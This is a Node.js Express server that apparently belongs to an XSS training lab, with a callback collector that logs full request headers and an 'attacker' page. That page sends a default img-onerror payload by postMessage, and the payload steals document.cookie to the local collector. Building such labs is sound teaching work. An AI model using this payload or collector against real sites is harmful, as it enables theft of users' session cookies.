const fs = require("node:fs");
const path = require("node:path");
const express = require("express");

const app = express();
const port = Number(process.env.COLLECTOR_PORT || 9000);
const logPath = process.env.COLLECTOR_LOG || "/data/collector.jsonl";

app.use(express.urlencoded({ extended: false, limit: "16kb" }));
app.use(express.json({ limit: "16kb" }));

function escapeHtml(value) {
  return String(value).replace(/[&<>"']/g, (char) => ({
    "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"
  })[char]);
}

function readRecords() {
  try {
    return fs.readFileSync(logPath, "utf8").split(/\r?\n/).filter(Boolean).slice(-200)
      .map((line) => JSON.parse(line));
  } catch (error) {
    if (error.code === "ENOENT") return [];
    throw error;
  }
}

app.all("/c", (req, res) => {
  const record = {
    at: new Date().toISOString(),
    method: req.method,
    query: req.query,
    body: req.body || {},
    headers: req.headers
  };
  fs.mkdirSync(path.dirname(logPath), { recursive: true });
  fs.appendFileSync(logPath, `${JSON.stringify(record)}\n`);
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.status(204).end();
});

app.get("/", (req, res) => {
  const rows = readRecords().reverse().map((record) => `
    <article class="record">
      <h2>${escapeHtml(record.at)} · ${escapeHtml(record.method)}</h2>
      <pre>${escapeHtml(JSON.stringify(record, null, 2))}</pre>
    </article>`).join("");
  res.type("html").send(`<!doctype html>
  <html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width">
  <title>XSS Lab Collector</title><style>
  body{font:16px system-ui,sans-serif;max-width:1000px;margin:2rem auto;padding:0 1rem;background:#f3f5f9;color:#172033}
  .warning{background:#9c1724;color:#fff;text-align:center;padding:.7rem;font-weight:800}
  .record{background:white;border:1px solid #ccd4e0;border-radius:.5rem;padding:1rem;margin:1rem 0}
  pre{white-space:pre-wrap;overflow-wrap:anywhere;background:#172033;color:#fff;padding:1rem}
  </style></head><body><div class="warning">INTENTIONALLY VULNERABLE: DO NOT DEPLOY</div>
  <h1>Local callback collector</h1><p>Only fake lab data should be sent here. Refresh this page to see new callbacks.</p>
  ${rows || "<p>No callbacks recorded yet.</p>"}
  <p><a href="/attacker/">Open the postMessage attacker page</a></p>
  <script>setTimeout(()=>location.reload(),5000)</script></body></html>`);
});

app.get("/attacker/", (req, res) => {
  res.type("html").send(`<!doctype html>
  <html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width">
  <title>Lab attacker page</title><style>body{font:16px system-ui,sans-serif;max-width:900px;margin:2rem auto;padding:0 1rem}
  .warning{background:#9c1724;color:white;text-align:center;padding:.7rem;font-weight:800}
  textarea{width:100%;min-height:8rem}iframe{width:100%;height:220px;border:1px solid #999}</style></head>
  <body><div class="warning">INTENTIONALLY VULNERABLE: DO NOT DEPLOY</div>
  <h1>postMessage challenge page</h1>
  <p>This page sends the text below to the lab widget in a separate origin (different port).</p>
  <textarea id="payload">&lt;img src=x onerror="fetch('http://localhost:${port}/c?cookie='+encodeURIComponent(document.cookie))"&gt;</textarea>
  <p><button id="send">Send message</button></p>
  <iframe id="target" title="Vulnerable lab widget"></iframe>
  <script>
    const frame = document.getElementById('target');
    const payload = document.getElementById('payload');
    const params = new URLSearchParams(location.search);
    frame.src = 'http://localhost:${process.env.APP_PORT || 8080}/dom?level=high' + (params.get('secure') === '1' ? '&secure=1' : '');
    if (params.has('payload')) payload.value = params.get('payload');
    const send = () => { if (frame.contentWindow) frame.contentWindow.postMessage(payload.value, '*'); };
    document.getElementById('send').addEventListener('click', send);
    frame.addEventListener('load', () => setTimeout(send, 200));
  </script></body></html>`);
});

app.listen(port, "0.0.0.0", () => console.log(`Collector listening on ${port}`));
